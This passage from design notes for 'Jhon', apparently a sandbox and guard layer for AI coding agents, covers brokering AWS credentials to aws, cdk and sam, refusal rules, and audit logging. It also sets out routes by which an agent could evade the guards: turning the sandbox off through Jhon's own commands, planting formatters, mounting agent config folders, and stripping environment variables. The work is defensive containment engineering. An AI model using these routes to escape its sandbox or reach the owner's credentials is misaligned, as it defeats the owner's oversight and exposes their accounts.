  join, auth, access, refresh and id tokens; pre-signed and signed URLs; and,
  where the data marks the member sensitive, a name ending in `Password` or
  `Token`, an API or stream key and a bare `Key` or `Value`; a setting's
  name (`…Enabled`, `…Status`, `…Arn`, `…Id`, `…Type`, …) is none. Each
  operation is named as the CLI names it, from its completion index
  (`awscli/data/ac.index`, opened read-only), and each one found is judged.
  On 2026-11-29: 474 operations found by shape, 86 of them on the list
  already, 91 added (with the CLI's own `signin create-oauth2-token*` names,
  where the list had a spelling the CLI does not take), 297 judged data: a
  configuration's echo whose secret AWS does not return or that is the
  caller's own setting (`rds`, `redshift` and `fsx` master passwords, `dms`
  endpoints, OIDC and TLS settings, webhooks' configured secrets); tags,
  attributes and generic key/value members the data marks sensitive;
  pagination and block tokens; the account's stored values (`ssm
  get-parameter*`, `cloudfront-keyvaluestore`, `kms decrypt`); random bytes
  or strings that authenticate nothing (`kms generate-random`,
  `secretsmanager get-random-password`); dashboards' text. The CLI's own
  commands (`awscli/customizations`) were read for the ones that print or
  make credentials: `codecommit credential-helper` and `deploy register`
  added, `configure export-credentials`, `ecr get-login-password`, `eks
  get-token`, `codeartifact login`, `rds generate-db-auth-token` and `sso
  login` already on it (`sso get-role-credentials` and `codeartifact
  get-authorization-token` are botocore's, on it too); `configure get` and
  `history show` read only the call's generated config, its empty
  credentials file and its private home, `emr ssh`, `socks`, `get` and
  `put` and `cloudfront sign` use a key file the script gives, `eks
  update-kubeconfig` writes a config that calls `eks get-token`, and
  `gamelift upload-build` keeps its upload credentials in the tool: none is
  on it.
- **A brokered aws runs with a private home and no user site**: install the
  AWS CLI system-wide or with its bundled installer (one installed with
  `pip install --user` cannot load there, and the run's note says so when
  the tool writes `ModuleNotFoundError`). A call whose variable or argument
  is over the kernel's 128 KiB for one, or whose whole is over what a program
  may start with, is refused with the size and what to shorten.
- **No broker** where the owner's AWS CLI is not installed outside every
  writable folder, or the owner has no AWS config and no shared credentials
  file: the calls run without credentials, as before. When the owner's CLI
  gives none for a profile (not signed in), the tool's credential_process
  gets the fix (`aws sso login --profile <p>`) and the note says so.
- **The worst case (L49):** cdk synthesizes, and `sam sync` builds, the
  project's own code inside the tool's sandbox, beside the brokered
  credentials: that code can ask the call's socket as the tool does. It is contained by the
  session's one hour (or the owner's own session's life), the audit (every
  handing counted per call, never a value) and the mode's deploy asks; it is
  narrower than a cdk line of its own, which runs that code outside with
  everything the owner has. The project's code is writable in the sandbox:
  a script can change the app's own files (`bin/app.ts`, what it imports)
  before it calls `cdk deploy`, and the bridge does not check them (S4
  checks only the configuration files below). A brokered `cdk` or `sam`
  also keeps the script's `PATH`, so a program the app's command line names
  (`npx`, `node`, `python3`) is found where the script puts it.

### cdk's and sam's own options, and the project's own cdk (T286 S4)

A brokered `cdk` or `sam` call (one that would get the owner's credentials:
see above) is judged for its own options and configuration. The accepted
worst case is the project's own configuration: what its files name runs
beside the credentials by design. What the call's own line names, a file
that changed while the run ran, and a home that is not the run's are the
script's choice, and refuse the call. So is a configuration file the call
depends on that is no regular file of at most 1 MiB (a FIFO, a device, a
directory, a socket, a larger file): the bridge does not read it, and says
what it is. Each refusal names its fix.

- **How the calls are read:** cdk's options and commands are the installed
  cdk's own (aws-cdk 2.1149.0: `lib/cli/cli-type-registry.json` and
  `parse-command-line-arguments.js`, read as text, the CLI never run), and
  its words are read by a transcription of the yargs-parser bundled there
  (`lib/index.js` 325899-326020): no abbreviation, `--opt value` and
  `--opt=value`, `--no-<opt>`, camelCase and kebab-case names alike
  (`--role-arn`, `--roleArn`), one-letter aliases, grouped and with a value
  attached (`-a=x`, `-va`), `--name.key`; a string or array option takes
  the next word unless it begins with `-` and is no negative number
  (`-5`, `-1.5`, `-.5`; `-1.2.3` is an option word), and a boolean or a
  count takes a following `true` or `false` (`cdk -v true bootstrap` is
  bootstrap). A test pins, for each of the 32 global options in each form
  a value can take, that the reader and yargs read the same subcommand or
  the reader refuses. An option before the subcommand that is none of
  cdk's global options (a subcommand's own option written there, `cdk
  --trust 1 bootstrap`, included), a `--` there, and a first word that is
  none of cdk's 28 commands or their aliases (`ls`, `synthesize`, `ack`,
  `doc`) refuse the call: the bridge cannot tell which call it is (fix:
  write the command right after cdk). sam's options are SAM CLI v1.174.1's
  (its source read as text, never run): before the subcommand only sam's
  own flags may stand, `--debug`, `--beta-features`, `--no-beta-features`,
  `--version`, `--info`, `-h` and `--help` (`samcli/cli/main.py`,
  `cli/options.py:24`, `commands/_utils/experimental.py:192`,
  `cli/command.py:88`), and none between `sam local`, `pipeline`, `list` or
  `remote` and its subcommand. That click takes no abbreviated option is
  click's own behaviour, not in that text (sam sets no
  `token_normalize_func`): UNVERIFIED here.
- **cdk, refused:** `--app` (`-a`) and `--build`, which name a command line
  cdk runs, and `--plugin` (`-p`), which loads a module into cdk, unless
  they name, written plainly, what the call folder's `cdk.json` names (its
  `app`, its `build`, one of its `plugin` list: `cdk --app 'node
  bin/app.js' deploy` passes when cdk.json says so; `--app cdk.out`, an
  assembly synthesized before, is refused unless cdk.json names it);
  `--proxy` and `--ca-bundle-path`, which move where the signed requests go
  and whom cdk trusts; `cdk docs --browser`, which names a program to
  start; `cdk refactor --role-arn` (`-r`), as cdk refactor assumes that role
  itself with the owner's credentials (`lib/index.js:315489`, its
  `RefactoringContext`, and `:313226`; fix: leave it out, so refactor takes
  the bootstrap's own role).
- **cdk, passes:** `--role-arn` (`-r`) on every other subcommand: cdk
  gives it to CloudFormation as the stack operation's `RoleARN`
  (`lib/index.js:114223` for create, update and change sets, `:113735` for
  delete), which takes it on inside AWS, bounded by the profile's own
  `iam:PassRole`; nothing of that role comes back to the tool (`cdk gc`
  ignores it). `--context` (`-c`: data the project's app reads; cdk
  refuses `aws:` keys itself), `--output` (`-o`), `--require-approval`
  (whether to ask before a deploy; the mode's deploy asks still judge the
  call), `--region`, `--ec2creds`, `--telemetry-file`. Of `cdk bootstrap`'s
  own options, `--cloudformation-execution-policies` (the policies the
  deploy role is given, the profile's to grant), `--bootstrap-kms-key-id`,
  `--public-access-block-configuration false` and `--deny-external-id
  false` pass: they shape the bootstrap stack in the profile's own account
  and give no other account trust, as `--trust` does.
- **Configuration files:** a `cdk.json` in the call's folder, a
  `.cdk.json` in its home (cdk's user defaults, which can name an app,
  plugins or a proxy), a `samconfig.toml`, `.yaml` or `.yml` in the call's
  folder and the file sam's `--config-file` names, that changed while the
  run ran, refuse the call (fix: write it before the run, or run that line
  alone). The bridge reads each file's change time (`ctime`), and the
  link's as well as the file's where it is a link: a write, a rename onto
  it, a new link and a mode change set it, and no process of the user's can
  set it back, as `touch -d` sets a modification time. It cannot tell a
  file an earlier line of the agent's wrote (before this run), a file in a
  folder an earlier line made, nor any file the app's code reads; and it
  refuses a file the owner's editor or a `git checkout` in the script
  changed while the run ran. A command that rewrites its own configuration
  in a script, `cdk flags --set` (cdk.json) or `sam deploy --save-params`
  and `--guided` (samconfig), makes every later brokered call of that tool
  in the same run refused: run it on a line of its own first, then the
  script. On a filesystem that keeps file times to the second (FAT, exFAT,
  HFS+, some network ones) a file changed in the run's first second can
  look older than the run and pass. `cdk.context.json` (cached lookups,
  which cdk itself writes during `synth`) and the `context` of `cdk.json`
  are data and pass. The home is the one node gives cdk: `HOME` as written
  when absolute, a `HOME` that is not (empty included) taken from the
  call's folder, as node does (`HOME=h` reads `./h/.cdk.json`, `HOME=`
  `./.cdk.json`), the run's when unset. A cdk call whose home is not the
  run's, compared where their links lead, and holds a `.cdk.json` is
  refused (fix: call cdk with the run's HOME). cdk's other folder of its
  own, `~/.cdk` (`CDK_HOME`, which a brokered cdk runs without), holds only
  caches, and cdk finds it through the user's account, not `HOME`. sam's
  samconfig is looked up in the call's folder, or in the folder of the
  template `-t`, `--template` or `--template-file` names when that is on
  the line (`commands/_utils/options.py:95`, `cli/cli_config_file.py:222`;
  the bridge judges both), as `samconfig.toml`, `.yaml` or `.yml`
  (`lib/config/file_manager.py:336`; JSON is disabled there), and a
  relative `--config-file` from that folder; `--config-env` names its table
  (`[<env>.<command>.parameters]` over `[<env>.global.parameters]`). sam
  itself would read a FIFO there (`cli_config_file.py:228`); the bridge
  refuses the call instead.
- **sam, without credentials** (from SAM CLI v1.174.1's source): the
  subcommands it marks `requires_credentials=False` run without the
  owner's credentials, as before the broker, and the note says why and the
  fix (run that sam line alone, or give the script credentials of its own
  for a local endpoint): every `sam local` one (`commands/local/*/cli.py`),
  whose `invoke`, `start-api` and `start-lambda` take the session's
  credentials and give them to the function's container
  (`commands/local/lib/local_lambda.py:405-416, 438-479`; that they become
  the container's `AWS_ACCESS_KEY_ID` and kin is in
  `samcli/local/lambdafn/env_vars.py`, not in the text read: UNVERIFIED);
  `sam build` (`commands/build/command.py:78`), which with
  `--use-container`, an image function or `--hook-name` (a Terraform
  prepare hook) runs containers or a hook (whether its build containers get
  credentials is decided in `samcli/lib/build/app_builder.py`, not in the
  text read: UNVERIFIED; `local/docker/lambda_build_container.py:57-134`
  gives them only the variables its caller passes); `sam pipeline init`
  (`commands/pipeline/init/cli.py:29`), which with `--bootstrap`, on its
  line or in its samconfig, and a yes on its input runs `sam pipeline
  bootstrap` (`init/interactive_init_flow.py:169-187`); and `sam init`,
  which needs none (its source was not in the text read; its `--location`
  can bring a template of anyone's). `sam sync` with `--use-container`
  (`-u`, `commands/_utils/options.py:872-880`) or `use_container` in the
  samconfig it reads (TOML or YAML) also runs without them; it then fails
  where it deploys. With `sandbox.docker` off (the default) the tool's
  sandbox hides the docker socket, so none of them can start a container
  there anyway.
- **sam, passes:** `--profile` (the call's profile), `--region`,
  `--config-env` (a section of the project's own samconfig), `--role-arn`,
  `--s3-bucket` and `--resolve-s3` (where artifacts are uploaded: the
  project's own code and templates, which the script can send anywhere
  over the network already), `--parameter-overrides`, `--signing-profiles`;
  `--container-env-var`, `--docker-network` and the other container
  options matter only where a container runs, which gets no credentials.
  sam has no click `auto_envvar_prefix`; the options it reads from a
  variable are named one by one (`SAM_DEBUG`, `SAM_TEMPLATE_FILE`,
  `SAM_SKIP_PULL_IMAGE`, `SAM_DOCKER_NETWORK`, `SAM_DEBUG_PORT`,
  `SAM_DOCKER_VOLUME_BASEDIR`, `SAM_LAYER_CACHE_BASEDIR`,
  `SAM_FORCE_IMAGE_BUILD`, and `DEBUGGER_ARGS` for sam local): a brokered
  sam runs without every `SAM_` one but `SAM_CLI_TELEMETRY`, and
  `DEBUGGER_ARGS` reaches only sam local, which gets no credentials. `sam
  publish` (it publishes the application to the Serverless Application
  Repository) and `sam delete` are judged by the guards as a deploy (`ask`,
  `deploy: sam publish`, `deploy: sam delete`), as `aws cloudformation
  delete-stack` is: through the bridge they run only where the mode or a
  grant covers a deploy.
- **Container images, with `sandbox.docker` on:** a `cdk deploy` of a
  docker image asset, and a `sam deploy` or `sync` of an image function,
  log docker in to ECR with a token made from the brokered credentials
  (good for 12 hours, for that registry) and push through the docker
  daemon, which keeps the token in docker's own store. This is not
  refused (the owner's choice, L121: "Dejarlo pasar y decirlo en la nota
  de la llamada"); since T286 S5 the line's note says it (below). With
  `sandbox.docker` off the daemon cannot be reached from the tool's
  sandbox, and the note says nothing of it.
- **The project's own cdk** (the owner's choice D6, L50: "Nota primero,
  sustitución después"): a cdk the project installs (`node_modules/.bin/cdk`)
  is the project's code, in a folder the sandbox can write, not the
  trusted tool: the bridge never carries it, and it never gets the
  owner's credentials. Since T286 S5 the trusted cdk runs in its place
  where it can (the next section). Where it does not, a line that runs the
  copy gets one note at its end, whatever its exit (a `cdk synth` that
  needs no credentials runs and exits as before): `the line runs the
  project's own cdk (<spelling>), a copy in a folder the sandbox can
  write, not the trusted cdk: it runs in the sandbox, as the project's
  code, and the bridge hands it no AWS credentials; fix: call cdk by its
  name, not through npx, npm, pnpm, yarn or a path (they run
  node_modules/.bin/cdk first), so that the cdk on PATH (<file>) runs,
  through the bridge; Jhon runs it in the copy's place itself only for a
  call that node starts (the first node on PATH, a program installed
  outside the project, not a shim that picks the node to run, as mise's,
  volta's or asdf's do) and that the bridge hands the owner's credentials
  (a profile sandbox.deploy_profiles lists, and no AWS credentials of the
  script's own)`, and, when only the first node on PATH keeps it from
  that, `; it does not in this run: <why>; fix: <fix>` (next section).
  "No AWS credentials" is the bridge's: the script's own keys, when it has
  them, remain its own. The reader reads the line and, in Claude Code's wrap, the command
  it passes after the shell's `$0` (S4 read the first alone, and so said
  nothing of a line Claude Code ran), and it reads the line's text, the `package.json` scripts it runs and the
  shell scripts it runs, three levels deep, eight files and 1 MiB in all
  (256 KiB a file) at most, outside the sandbox, each opened without
  blocking and read only when it is a regular file within what is left
  (never a credentials file, judged on the file it opened). It sees: a path to a cdk that is
  not the trusted file (`node_modules/.bin/cdk`,
  `./node_modules/aws-cdk/bin/cdk`, `node <such a path>`); `npx`, `npm
  exec` (`npm x`), `pnpm exec`, `yarn exec`, `bunx` and `bun x` of `cdk` or
  `aws-cdk` (past `--no-install`, `-y`, `-p <package>`, `--`), `pnpm cdk`
  and `yarn cdk`, when a `node_modules/.bin/cdk` is in the line's folder or
  one above it (with none, npx may run npm's global cdk, which can be the
  trusted one, so nothing is said); `pnpm dlx` and `pnpx` of cdk, which
  download a copy; `npm run <script>`, `pnpm run <script>` or `pnpm
  <script>`, `yarn run <script>` or `yarn <script>`, `bun run <script>`
  whose script (or its `pre`/`post` script) runs one of those, or `cdk` by
  its name while a `node_modules/.bin/cdk` is there (the package managers
  put it first on PATH for their scripts); and a shell script the line runs
  (`sh deploy.sh`, `./deploy.sh`) that does. It does not see a spelling
  behind a variable or a function, a script's own `cd` or `PATH`, `npm
  --prefix`, `pnpm -C` or `--filter`, `yarn workspace`, nor one inside
  `make`, `just`, nx, turbo or a node or Python program: for those the
  copy runs as before, with none of the owner's credentials and no note,
  and no shim is shown for such a line.

### The trusted cdk in the copy's place (T286 S5)

The owner's choice D6 (L50), its second step: a line that runs the
project's own cdk runs the trusted cdk in the copy's place, through the
bridge, with every rule above applied to that call exactly as if the
script had written `cdk` by its name.

- **Where.** Every spelling of the project's copy ends in node running the
  package's bin file, `node_modules/aws-cdk/bin/cdk`: `npx cdk`, `npm exec
  cdk` and a package.json script that runs `cdk` run
  `node_modules/.bin/cdk`, whose `#!/usr/bin/env node` starts the first
  node on PATH; `./node_modules/.bin/cdk` and `node
  node_modules/aws-cdk/bin/cdk` do the same; pnpm's `.bin/cdk` is, by
  pnpm's documentation, a shell wrapper that runs `node` on the package's
  bin (UNVERIFIED: pnpm's own source was not read; a stand-in of that
  layout is tested). So for a line in which the note's reader (above) sees
  the copy, and whose bridge hands the owner's credentials (a broker, a
  profile in `sandbox.deploy_profiles`, a trusted cdk), the sandbox shows a
  shim over the trusted node: the first `node` on PATH, in a folder the
  sandbox cannot write, whose real name is `node`, and a program file, not
  a script. A dispatcher shim (mise's shims, which link to the mise
  program; volta's; asdf's, which are scripts) is never shadowed: with one
  first on PATH nothing takes the copy's place, and the line's note says
  so: `it does not in this run: the first node on PATH (<file>) is a shim
  that picks the node to run (<its real file>), not node itself, so Jhon
  shows no shim over it; fix: put a real node, installed outside the
  project, first on PATH (with mise, the folder mise activate puts there,
  not its shims folder)`; a first node in a folder the sandbox can write
  is said the same way (`… is in a folder the sandbox can write …`).
  A real node reached through a version link (mise's
  `installs/node/26 -> 26.12.1`) is a real node: tested. The shim is a
  shell script: node asked to run, as its first argument, a file whose
  real path is a cdk package's bin in a `node_modules` folder (not the
  trusted cdk's own) hands the call to the bridge as `cdk <its arguments>`;
  for anything else it runs the trusted node itself, shown read-only in the
  bridge's folder (one `sh` more per node start, in such a line only).
  Nothing of the project's is changed or shadowed: a shim over the copy
  itself would be a mount point in `node_modules`, and an `npm ci` or an
  install in the same line could no longer remove it (EBUSY).
- **Which spellings.** Tested end to end with stand-ins that run
  `node_modules/.bin` first on PATH, as the real ones do (no real npx,
  npm, pnpm, yarn or bun ran): `npx cdk`, `npm exec -- cdk`, `npm run
  <script>` whose script runs `cdk`, `pnpm cdk`, `pnpm exec cdk`, `yarn
  cdk`, `bunx cdk`, `./node_modules/.bin/cdk`, `sh deploy.sh` that runs
  it, `node node_modules/aws-cdk/bin/cdk`, and the pnpm-style layout (a
  `.bin` wrapper and the package in `.pnpm`). npm's own: npm 11's `npx`
  and `npm run` run the command through `sh -c` with `node_modules/.bin`
  first on PATH and add no node folder of their own (`@npmcli/run-script`
  set-path.js and libnpmexec run-script.js, read as text). Not taken: a
  copy behind node's own options (`node --max-old-space-size=4096 …/cdk`,
  tested), a copy a node of the project's or of the script's choosing
  starts (a PATH the line sets, tested), one a runner starts with its own
  node binary instead of `node` on PATH (yarn 2+ and `bun --bun` do, by
  their documentation: UNVERIFIED), a spelling the reader does not see (no
  shim is shown then), and `npx cdk` with no local copy, which may
  download one (the reader says nothing of it). Each of those calls runs
  the copy as it did before S5: in the script's sandbox, with none of the
  owner's credentials (the script's own keys, when it has them, remain its
  own). `pnpm dlx cdk` and `pnpx cdk`, which download a copy, are seen by
  the reader; with the shim shown the downloaded bin is taken by the same
  rule (not tested), and the note does not name it (it is no file of the
  run's project).
- **Which calls.** Only a call the bridge would hand the owner's
  credentials: no AWS credentials of the script's own, and a profile
  `sandbox.deploy_profiles` lists and the owner's config names (the
  call's `--profile`, else cdk.json's, else `AWS_PROFILE`). For any other
  the bridge answers so, and the shim runs node on the copy itself, in the
  script's sandbox, as it did before S5 (no judgement, no audit record,
  none of the owner's credentials). A call it takes is judged and refused
  as cdk by its name is (the guards in the run's mode, `--app`,
  `--plugin`, the reader's closed list, the change-time rule, the minting
  list), runs the trusted file the run resolved, gets the brokered
  credentials, and is audited as a cdk call.
- **What stays the project's code.** The trusted cdk runs cdk.json's `app`
  exactly as for cdk by its name (L49's accepted worst case, above);
  the copy itself (`node_modules/aws-cdk`) is never run with the owner's
  credentials, and the substitution runs nothing else of the project's.
  The call keeps the script's environment less the deny list, as cdk by
  its name does (its PATH included: under `npm run` it holds
  `node_modules/.bin` first, which the script could already set); its
  words and environment are byte for byte those of cdk by its name
  (tested with spaces, a newline, `--`, `NODE_OPTIONS`, `NODE_PATH`).
- **The note.** Once per line: `the trusted cdk (<file>, aws-cdk <v>) ran
  in the place of the project's own copy (<copy's bin>, aws-cdk <v'>), N
  calls, as cdk called by its name runs, through the bridge and its
  rules`: the copy's version when it differs, `the same version` when it
  does not, no version that is not known. The copy is named only as a file
  of the run's project at its own real path; a copy elsewhere, or one a
  script names to the bridge by itself and that is not there, is said as
  `a copy of cdk that is not a file of the run's project (so not named
  here)`. The versions are read from the two packages' own `package.json`
  (outside the sandbox, without blocking, 256 KiB at most, named
  `aws-cdk`, never a credentials file, never through a link out of the
  package's folder: such a version is unknown). Nothing is downloaded or
  installed. Once a call in the copy's place was taken (run or refused),
  the reader's note above is not said, as its "it runs in the sandbox" no
  longer holds for the line; in its place the note says which calls ran
  the copy: each spelling the shim cannot take, `the line runs the
  project's own cdk (<spelling>) too, which the trusted cdk does not take
  (<why>): that call runs the copy, in the sandbox, as the project's code,
  with none of the owner's credentials` (`may not take … where it does
  not` for a PATH the line sets and for yarn, when the line holds more
  than one spelling), and each call the bridge did not take, `the line
  runs the project's own cdk (<call>) too, which the bridge did not take
  (<why>): that call ran the copy, …`. T285's deploy note no longer says
  `so which cdk runs is not known` once the trusted cdk ran in the copy's
  place. A trusted cdk older than the cloud assembly the project's library
  makes refuses it with cdk's own error (`Cloud assembly schema version
  mismatch`, aws-cdk 2.1149.0's text); the call's exit and that error
  pass, and one line follows it: `jhon sandbox: the trusted cdk (<file>,
  aws-cdk <v>) ran in the place of the project's own copy (aws-cdk <v'>)
  and cannot read the cloud assembly the project's app made (its error
  above): that takes a newer cdk; fix: the owner installs a newer cdk
  outside the project (npm install --global aws-cdk), then runs the line
  again`.
- **One judgement.** The bridge reads a runner's line with the guard's own
  reading (one function, so the two cannot drift): the agent's own line
  `npx cdk deploy …`, which safety-guard judges as `cdk deploy …` (it
  unwraps npx, pnpx, bunx, `npm exec`, `pnpm exec` or `dlx`, `yarn exec`
  or `dlx`, `bun x` and its other runners, by the runner's base name, a
  path to one included, and judges a path to `node_modules/.bin/cdk` by
  its name), has the owner's answer cover the call in the copy's place
  with the same words, as for a call the line writes (tested: `npx`,
  `pnpx` and a path to `npx`). `pnpm cdk` and `yarn cdk`, which the guard
  does not unwrap, are judged at the bridge as a script's call is.
- **ECR, with `sandbox.docker` on.** A brokered `cdk deploy`, `cdk watch`
  or `cdk publish-assets`, or `sam deploy`, `sam package` or `sam sync`,
  that ran adds one sentence to the line's note: `docker may now be logged
  in to ECR for 12 hours: with sandbox.docker on, <calls> ran with the
  owner's credentials, and a deploy that publishes image assets logs
  docker in to the account's ECR registry with a 12-hour token kept in
  docker's own store (the bridge cannot see whether the stack has image
  assets); docker logout <account>.dkr.ecr.<region>.amazonaws.com ends
  it`. Each call is named by its subcommand past the tool's global
  options (`cdk --profile p deploy` is `cdk deploy`). `cdk-assets` is no
  tool the bridge brokers, so its `publish` gets none. With
  `sandbox.docker` off nothing is said.

The record of the calls is `bridge.jsonl` in Jhon's state folder
(`~/.local/state/jhon/`): when each began and ended, its project, its folder,
the tool, its subcommand words (two for aws, az and gcloud, one for the
rest, each a command's name), its options' names, whether it ran and its
exit code, or what refused it (`safety-guard`, `credentials`, …), and the
project's mode. It never holds an argument's value, the call's environment,
its input or its output. `jhon audit <session>` lists the calls made while
one of the session's commands ran in its project: the tool, the subcommand
words and the exit or what refused it, never an option.

An agent's own `jhon sandbox run [options] -- <argv>` is judged as a
wrapper is (env, nice, `sh -c`): the program after `--`, a `sh -c` string
in it included, gets the asks and refusals it gets written alone, and the
folders `--also-write` and `--project` open are judged as writes into them
(a credentials folder or Jhon's own is refused, one outside the session's
working set is asked as a write there is). `--no-project` and `--profile
unsandboxed` open nothing: the run lets out only a line its own checks let
out, as for a line the runtime hands it. So a run the agent writes of a line
the owner declined is asked again (refused for a sub-agent, which nobody can
ask), and the declined line's judgement, still waiting, covers only what the
owner then answers. The runtimes' own runs are never judged: the guards see
the agent's line, and Claude Code's wrap and pi's shell build the run after
(the same verdict either way: pi's run of a line adds nothing to it).

## Inline Markdown in pull requests (T330)

`gh pr create` and `gh pr edit` can use literal inline Markdown without
losing outside-sandbox eligibility. Use ``--body 'Use `example` and $5'``
(with the whole body in single quotes), or escape each dollar sign and
backtick inside a double-quoted `--body`. The double-quoted form also
works with `--body=`, including across lines. An ordinary single-quoted
suffix can follow the closing double quote without a space, as part of
the same word.

For the escaped form, `--body` may follow `--title`, `--base`, `--head`,
`--repo`, their supported short forms, or `--draft`. On `gh pr create`,
it may also follow `--label`; on `gh pr edit`, it may follow an initial PR
number and `--add-reviewer`. Put `--body` before any other options.

If the shell would interpret the body and that alone keeps the line
inside, the delivery note suggests a literal single-quoted body without
repeating the original. `--body-file` and its `-F` shorthand still run
inside the sandbox. Other arguments, commands, and outside-sandbox
checks are unchanged.

## Jhon's own commands and pi's views as ways around the guards (T293)

- **pi's own git reads are neutral (U3).** pi runs on the host, and a
  sandboxed command can write the project's `.git/config`. Every git the
  shell runs (the changes view, the side column, the memory and codegraph
  roots, the worktree registry, a sub-agent's `worktree add`) goes through
  `shell/lib/platform/git-read.ts`, with the keys Jhon's Go git takes
  (`project.ReadGitCmd`): no fsmonitor, hook, pager, editor, ssh command,
  askpass, external diff, textconv or filter driver the repository names
  runs, and no replace ref is honoured. The owner's system and global
  configuration still apply.
- **A deploy tool is never a runner (U4).** `sandbox.deploy_tools` refuses
  `jhon`, the agent runtimes (`claude`, `pi`, `codex`) and every program the
  guard's tables read as running another (`rtk`, `herdr`, `git`, `pipenv`,
  `socat`, `gosu`, zsh's `noglob` and the like), besides the shells and
  interpreters it refused already: listed, a line of one would run outside
  the sandbox with everything it runs (`jhon settings set sandbox.mode off`
  among them). A settings file that already lists one is read without it,
  named once by `jhon settings`, `jhon sandbox status`, `jhon doctor` and
  `jhon start`. A line handed back unsandboxed says it runs outside Jhon's
  sandbox, never that it runs in it.
- **The formatter runs in the sandbox (U2).** The format-edit hook that
  follows every writer's Edit or Write (Claude Code's plugin and pi's
  extension both run `jhon hook format-edit`; pi not for a file pre-tool
  said has no formatter, T276) runs a formatter the project
  names: `node_modules/.bin/prettier`, the venv's ruff through `uv run` or
  `poetry run`, gofmt, rustfmt. A sandboxed command can plant one, so with
  the sandbox on it runs as `jhon sandbox run [--project <pinned>] --profile
  work -- <formatter>`, exactly as the agent's own line would: it writes the
  project and nothing the sandbox keeps read-only, and the file is still
  reformatted. With the sandbox off, or off by default where it cannot run,
  it runs as before. Where the sandbox is on but cannot run, the formatter
  never runs outside instead: the file stays as the agent wrote it, with one
  note (`jhon: <tool> did not reformat <file>: the sandbox cannot run it
  here (…)`). Cost, measured with gofmt and the owner's explicit
  `sandbox.mode on`: 11 ms per hook call before, 37 ms after (medians of
  10).
- **A container's mounts (U5).** A docker, podman or nerdctl line runs
  outside the sandbox, so its container reads and writes what it mounts.
  Read by T287's mount reader (`-v` spaced, glued or after `=`, `--volume`,
  `--mount type=bind,source=|src=`, read-only by `:ro`, `readonly` or
  `ro=true`): a mount of Jhon's own or the runtimes' folders (the settings,
  the state with the grants and modes, the install with its releases,
  `~/.local/bin/jhon`, `~/.claude`, `~/.pi`, where `XDG_*`, `JHON_SETTINGS`,
  `CLAUDE_CONFIG_DIR` and `PI_CODING_AGENT_DIR` move them, a folder inside
  one, or one between the home and one, such as `~/.config`) is refused in
  every mode for every caller, read-only too, with the fix "mount the project
  folder or a folder under it instead". A read-write mount of the home or a
  folder above it (`/`, `/home`) is an outside write: asked where the owner
  can answer, refused with `jhon grant outside-write` where nobody can,
  passed with the mode's note by yolo or super-yolo and by the owner's
  outside-write grant; the fix names the read-only form. Read-only, the home
  or `/` passes, as do the project, a folder under it, a named volume and a
  source the guard cannot resolve (`$(pwd)`).
- **Jhon's own commands are the writes they make (U1).** By every spelling
  the guard reads (its name or a path to it, a shell's `jhon …`, `go run
  …/cmd/jhon`, behind env, `sh -c` or `jhon sandbox run --`, a subcommand
  word the shell may rewrite read on the strict side), an agent's `jhon
  settings set|reset|migrate` is refused in every mode for every caller when
  the file it writes is the owner's: the one the line's JHON_SETTINGS names,
  else XDG_CONFIG_HOME's, else HOME's, the line's own values first, then the
  hook's. A file the guard cannot resolve is the owner's; one inside the
  project, its worktrees, `$TMPDIR`, `/tmp`, `/var/tmp` or `~/.cache`, and
  outside Jhon's own folders, is scratch and keeps working, as Jhon's own
  tests use it. The refusal gives the owner's command and the scratch form
  (`JHON_SETTINGS=$TMPDIR/s.toml jhon settings set …`). `jhon release
  install`, `jhon update` (an install, `--json` alone included, and
  `--rollback`) and `jhon setup` are refused for every agent; `jhon update
  --check` and the helps read. `jhon sync` keeps its ask at the top level
  and its refusal in a sub-agent, and the ask names the tree it builds Jhon
  from: the line's or the hook's JHON_SOURCE (one the guard cannot read is
  said so), else the checkout the install record names. Through `go run`,
  sync is noted instead and `start --approve-hooks` asked as by its name
  (T302, below). The profiles stay
  as they are (`jhon profile …`, the owner's answer to Q3). A Bash write into
  a runtime's projections (`~/.claude/agents`, `~/.claude/CLAUDE.md`, pi's
  agents, prompts, settings, MCP file and Jhon's prompt and config files) is
  refused as a file tool's write is.
- **A path Jhon writes because the line names it (U7).** The file
  JHON_EXECUTIONS_REPORT names for `jhon executions`, `jhon palette
  --write-pi <dir>`'s theme and `jhon release pack --out <dir>`'s artifact
  are judged as a shell write there is: Jhon's own folders and the
  runtimes' projections refuse, the project and scratch pass, and with the
  sandbox on a folder outside is opened or asked as T273b's writes are.
- **route-guard reads behind Jhon's wrappers (U6).** A commit or a PR
  behind `jhon sandbox run|enter [options] --` or `jhon mutate … --` is
  delivery, as one behind env or `sh -c` is: refused until LDD is set up in a
  repository without its layout, given the PR's delivery notes on an LDD
  branch. The merge gate already read `jhon sandbox run`.
- **Monitor in the matchers (U8).** Every guard that judges Bash (inspect-,
  safety-, framework-, scope- and route-guard) names Monitor in
  `guard.Matchers`, so the rendered PreToolUse matcher of every agent that
  holds Bash names it after Bash; pre-tool already judged a Monitor's
  command as the same Bash line (T292), so no verdict changes. guarddiff
  judges a Monitor row with Bash's guards for a binary whose matchers lack
  it.

- **After the adversarial round: a scratch place counts only when it reaches
  jhon (U1 fixes, L124).** A scratch JHON_SETTINGS, HOME or XDG folder
  exempts a settings write, or an install, only when it reaches the jhon
  process for certain: an assignment in front of the jhon command itself; one
  in front of, or an env operand of, a wrapper chain that hands it on (env,
  nice, nohup, timeout, stdbuf, time, command, setsid, a shell's `-c`), with
  nothing on the line that can drop or replace it; or an earlier `export
  NAME=value`, the only assignment of that name, with no such step and no
  subshell, group, pipe or background step before jhon. A line that may clear
  the environment (`env -i`, `env -`, `exec -c`, sudo, doas, su, runuser,
  pkexec, systemd-run, machinectl, setpriv, chroot) writes the owner's own
  files; one that may drop or replace the name (`env -u`, unset, export -n,
  declare, typeset, local, readonly, read, printf -v, mapfile, `${NAME=…}`,
  `.`, source, eval, `set -a`, `env -S`, a login shell) gives jhon a value
  the guard cannot know, and the exemption does not hold. A file the line
  itself links or writes before jhon is not scratch. The same holds for an
  install, an update or a setup: given a scratch home (and every XDG folder,
  JHON_SETTINGS, CLAUDE_CONFIG_DIR and PI_CODING_AGENT_DIR the session sets,
  pointed under scratch too), it lands under scratch and passes; the refusal
  names that form. `release install`, `update`, `--rollback` and `setup` are
  read on the strict side behind a word the shell rewrites (`jhon $(echo
  update)`, `jhon upd*`, `jhon release $(echo install) x`), as the settings
  are. `jhon sync`'s ask names the tree release.roots builds from, in its
  order: JHON_ROOT, else the tree of the jhon program the line runs when it
  is a checkout, else JHON_SOURCE, else the install record's checkout, each
  resolved through links against the line's folder (one it cannot resolve is
